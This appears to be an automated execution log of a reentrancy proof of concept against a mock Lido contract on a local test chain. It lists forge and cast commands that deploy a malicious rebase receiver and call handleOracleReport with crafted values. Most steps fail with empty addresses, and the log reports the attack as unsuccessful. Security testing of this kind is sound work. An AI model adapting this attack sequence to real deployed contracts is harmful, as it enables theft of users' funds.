# Complete Reentrancy Attack Execution Log

Execution Date: Sat Nov 15 10:43:02 PST 2025
RPC URL: http://127.0.0.1:8545
Origin Account: 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266

---

## STEP 1: Deploy MockLido Contract

### Command:
```bash
forge create contracts/MockLido.sol:MockLido \
  --rpc-url http://127.0.0.1:8545 \
  --unlocked \
  --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266
```

### Output:
```
No files changed, compilation skipped
Warning: Dry run enabled, not broadcasting transaction

Contract: MockLido
Transaction: {
  "from": "0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266",
  "to": null,
  "maxFeePerGas": "0xb0baf65",
  "maxPriorityFeePerGas": "0x1",
  "gas": "0x47ec6",
  "input": "0x608060405234801561001057600080fd5b506a0723dbf43ba84c981400006001556a05db794d85f9b8580400006002556003805460ff19169055610384806100486000396000f3fe608060405234801561001057600080fd5b50600436106100885760003560e01c80639fff39f51161005b5780639fff39f5146100d3578063d41265c3146100e8578063d5002f2e14610118578063d680a8761461012057600080fd5b806337cfdaca1461008d5780633a98ef39146100a457806341ca3f43146100ad57806369415b86146100ca575b600080fd5b6001545b6040519081526020015b60405180910390f35b61009160025481565b6003546100ba9060ff1681565b604051901515815260200161009b565b61009160015481565b6100e66100e13660046102b6565b61014b565b005b6100e66100f636600461031e565b600080546001600160a01b0319166001600160a01b0392909216919091179055565b600254610091565b600054610133906001600160a01b031681565b6040516001600160a01b03909116815260200161009b565b60035460ff161561018f57604051600181527fc4ed923623009fda3468b45a4155f74b87a03703afed8b2b2d078e7edd4602aa9060200160405180910390a16102aa565b60028054600180546003805460ff19168317905592859055839055604080518d8152602081018d9052908101829052606081018390526080810185905260a081018490529091907fbe4afc43354b1cd21a4225cbb1aade7edb5efb696725bbd19b3e9cc1efd20d3c9060c00160405180910390a16000546001600160a01b03161561029d57600080546040516302244dbb60e61b8152600481018f9052602481018e905260448101859052606481018490526084810187905260a4810186905260c48101929092526001600160a01b0316906389136ec09060e401600060405180830381600087803b15801561028457600080fd5b505af1158015610298573d6000803e3d6000fd5b505050505b50506003805460ff191690555b50505050505050505050565b6000806000806000806000806000806101408b8d0312156102d657600080fd5b505088359a60208a01359a5060408a013599606081013599506080810135985060a0810135975060c0810135965060e081013595506101008101359450610120013592509050565b60006020828403121561033057600080fd5b81356001600160a01b038116811461034757600080fd5b939250505056fea264697066735822122084547085b458a0887e07fc940cd4abcff0c9576a727dcda392a3c2f283184f9964736f6c63430008090033",
  "nonce": "0x13",
  "chainId": "0x7a69"
}
ABI: [
  {
    "type": "constructor",
    "inputs": [],
    "stateMutability": "nonpayable"
  },
  {
    "type": "function",
    "name": "getTotalPooledEther",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "uint256",
        "internalType": "uint256"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "function",
    "name": "getTotalShares",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "uint256",
        "internalType": "uint256"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "function",
    "name": "handleOracleReport",
    "inputs": [
      {
        "name": "_reportTimestamp",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_timeElapsed",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_clValidators",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_clBalance",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_sharesRequestedToBurn",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_withdrawalVaultBalance",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_elRewardsVaultBalance",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_sharesRequestedToBurnFromWithdrawalQueue",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_postTotalShares",
        "type": "uint256",
        "internalType": "uint256"
      },
      {
        "name": "_postTotalPooledEther",
        "type": "uint256",
        "internalType": "uint256"
      }
    ],
    "outputs": [],
    "stateMutability": "nonpayable"
  },
  {
    "type": "function",
    "name": "postTokenRebaseReceiver",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "address",
        "internalType": "address"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "function",
    "name": "reentrancyGuard",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "bool",
        "internalType": "bool"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "function",
    "name": "setPostTokenRebaseReceiver",
    "inputs": [
      {
        "name": "_receiver",
        "type": "address",
        "internalType": "address"
      }
    ],
    "outputs": [],
    "stateMutability": "nonpayable"
  },
  {
    "type": "function",
    "name": "totalPooledEther",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "uint256",
        "internalType": "uint256"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "function",
    "name": "totalShares",
    "inputs": [],
    "outputs": [
      {
        "name": "",
        "type": "uint256",
        "internalType": "uint256"
      }
    ],
    "stateMutability": "view"
  },
  {
    "type": "event",
    "name": "OracleReportHandled",
    "inputs": [
      {
        "name": "reportTimestamp",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      },
      {
        "name": "timeElapsed",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      },
      {
        "name": "preTotalShares",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      },
      {
        "name": "preTotalPooledEther",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      },
      {
        "name": "postTotalShares",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      },
      {
        "name": "postTotalPooledEther",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      }
    ],
    "anonymous": false
  },
  {
    "type": "event",
    "name": "ReentrancyDetected",
    "inputs": [
      {
        "name": "attemptCount",
        "type": "uint256",
        "indexed": false,
        "internalType": "uint256"
      }
    ],
    "anonymous": false
  }
]

Warning: To broadcast this transaction, add --broadcast to the previous command. See forge create --help for more.
```

Extracted MockLido address: 

---

## STEP 2: Deploy MaliciousPostTokenRebaseReceiver

### Command:
```bash
BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)
ARGS=$(cast abi-encode "constructor(address)" )
DATA=${BYTECODE}${ARGS:2}

cast send \
  --rpc-url http://127.0.0.1:8545 \
  --unlocked \
  --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 \
  --create "$DATA"
```

### Output:
```
Error: Failed to estimate gas: server returned an error response: error code 3: execution reverted, data: "0x"
```

Extracted Malicious contract address: 

---

## STEP 3: Register Malicious Contract as PostTokenRebaseReceiver

### Command:
```bash
cast send  \
  "setPostTokenRebaseReceiver(address)" \
   \
  --rpc-url http://127.0.0.1:8545 \
  --unlocked \
  --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266
```

### Output:
```
error: invalid value 'setPostTokenRebaseReceiver(address)' for '[TO]': odd number of digits

For more information, try '--help'.
```

---

## STEP 4: Verify Registration

### Command:
```bash
cast call  "postTokenRebaseReceiver()" --rpc-url http://127.0.0.1:8545
```

### Output:
```
error: invalid value 'postTokenRebaseReceiver()' for '[TO]': odd number of digits

For more information, try '--help'.
```

Decoded address: error: unexpected argument '--to-address' found

  tip: a similar argument exists: '--threads'

Usage: cast --threads <THREADS> <COMMAND>

For more information, try '--help'.

---

## STEP 5: Check Initial Protocol State

### Total Pooled Ether:
```bash
cast call  "getTotalPooledEther()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'getTotalPooledEther()' for '[TO]': odd number of digits

For more information, try '--help'.
```

### Total Shares:
```bash
cast call  "getTotalShares()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'getTotalShares()' for '[TO]': invalid string length

For more information, try '--help'.
```

### Reentrancy Count (Pre-Attack):
```bash
cast call  "reentrancyCount()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'reentrancyCount()' for '[TO]': odd number of digits

For more information, try '--help'.
```

### Attacked Flag (Pre-Attack):
```bash
cast call  "attacked()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'attacked()' for '[TO]': invalid string length

For more information, try '--help'.
```

---

## STEP 6: Generate Attack Calldata

### Command:
```bash
TIMESTAMP=$(date +%s)
cast calldata \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $TIMESTAMP 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000
```

### Timestamp:
```
1763232184
```

### Output:
```
0x9fff39f5000000000000000000000000000000000000000000000000000000006918c9b8000000000000000000000000000000000000000000000000000000000001518000000000000000000000000000000000000000000000000000000000000003e80000000000000000000000000000000000000000000001e7e4171bf4d3a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000005dbabfd4143e0b640000000000000000000000000000000000000000000000007241bde2515b081a00000
```

---

## STEP 7: Execute Reentrancy Attack

### Command:
```bash
cast send  \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  1763232184 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000 \
  --rpc-url http://127.0.0.1:8545 \
  --unlocked \
  --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266
```

### Output:
```
error: invalid value 'handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)' for '[TO]': odd number of digits

For more information, try '--help'.
```

Transaction Hash: 

---

## STEP 8: Retrieve Full Transaction Receipt

### Command:
```bash
cast receipt  --rpc-url http://127.0.0.1:8545
```

### Output:
```
error: the following required arguments were not provided:
  <TX_HASH>

Usage: cast receipt --rpc-url <URL> <TX_HASH> [FIELD]

For more information, try '--help'.
```

---

## STEP 9: Verify Attack Results

### Reentrancy Count (Post-Attack):
```bash
cast call  "reentrancyCount()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'reentrancyCount()' for '[TO]': odd number of digits

For more information, try '--help'.
```
Decoded: error: unexpected argument 'invalid' found

Usage: cast to-dec [OPTIONS] [VALUE]

For more information, try '--help'.

### Attacked Flag (Post-Attack):
```bash
cast call  "attacked()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'attacked()' for '[TO]': invalid string length

For more information, try '--help'.
```
Decoded: error: unexpected argument 'invalid' found

Usage: cast to-dec [OPTIONS] [VALUE]

For more information, try '--help'. (1 = true, 0 = false)

### Total Pooled Ether (Post-Attack):
```bash
cast call  "getTotalPooledEther()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'getTotalPooledEther()' for '[TO]': odd number of digits

For more information, try '--help'.
```

### Total Shares (Post-Attack):
```bash
cast call  "getTotalShares()" --rpc-url http://127.0.0.1:8545
```
```
error: invalid value 'getTotalShares()' for '[TO]': invalid string length

For more information, try '--help'.
```

---

## STEP 10: Block Information

### Command:
```bash
cast block  --rpc-url http://127.0.0.1:8545
```

### Output:
```


baseFeePerGas        92657586
difficulty           0
extraData            0x
gasLimit             30000000
gasUsed              55197
hash                 0x9f29d217b2746898fe08d380f12ee0207fc5d35739b0b120a85f092adc853cb8
logsBloom            0x00000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000010000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000040000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000020000000000000000200400000000000000000000000000000000000000000000000000000000000000000000000000040010000000000000000001000000000000000000000008000000000000000000000000000000000000000000000000000000000800000000000000000
miner                0x0000000000000000000000000000000000000000
mixHash              0xe47f979aac095210a3e37cbfa02e64ae5e7255c59e0050314cb56d78c73d968f
nonce                0x0000000000000000
number               19
parentHash           0xacc11af962cc14dd2a2a56c41d4c3c74580bdef0f4d523816ef88aa53962d015
parentBeaconRoot     0x0000000000000000000000000000000000000000000000000000000000000000
transactionsRoot     0x702a73432efac5ce8cd7c074b5d93b34a4f0aa39bdb15626958c4421b1f0eb17
receiptsRoot         0xc3bc2eea3dd86c5ee02750099cca69d73e3079fdb6fd6392007935c917c3e88e
sha3Uncles           0x1dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347
size                 1057
stateRoot            0x42fb92bc343f732fe96f71c47db66f92f873c37996f5f4682ba7d7a15811e371
timestamp            1763231963 (Sat, 15 Nov 2025 18:39:23 +0000)
withdrawalsRoot      0x56e81f171bcc55a6ff8345e692c0f86e5b48e01b996cadc001622fb5e363b421
totalDifficulty      0
blobGasUsed          0
excessBlobGas        0
requestsHash         0xe3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
transactions:        [
	0x0d1944985b6d98f3d219f05221f2450924bad1061ef91a5e0a95a9a4a7333716
]
```

---

## SUMMARY

- MockLido Contract: 
- Malicious Contract: 
- Attack Transaction: 
- Block Number: 
- Reentrancy Count: error: unexpected argument 'invalid' found

Usage: cast to-dec [OPTIONS] [VALUE]

For more information, try '--help'.
- Attack Successful: "NO"

---

Execution completed at: Sat Nov 15 10:43:04 PST 2025
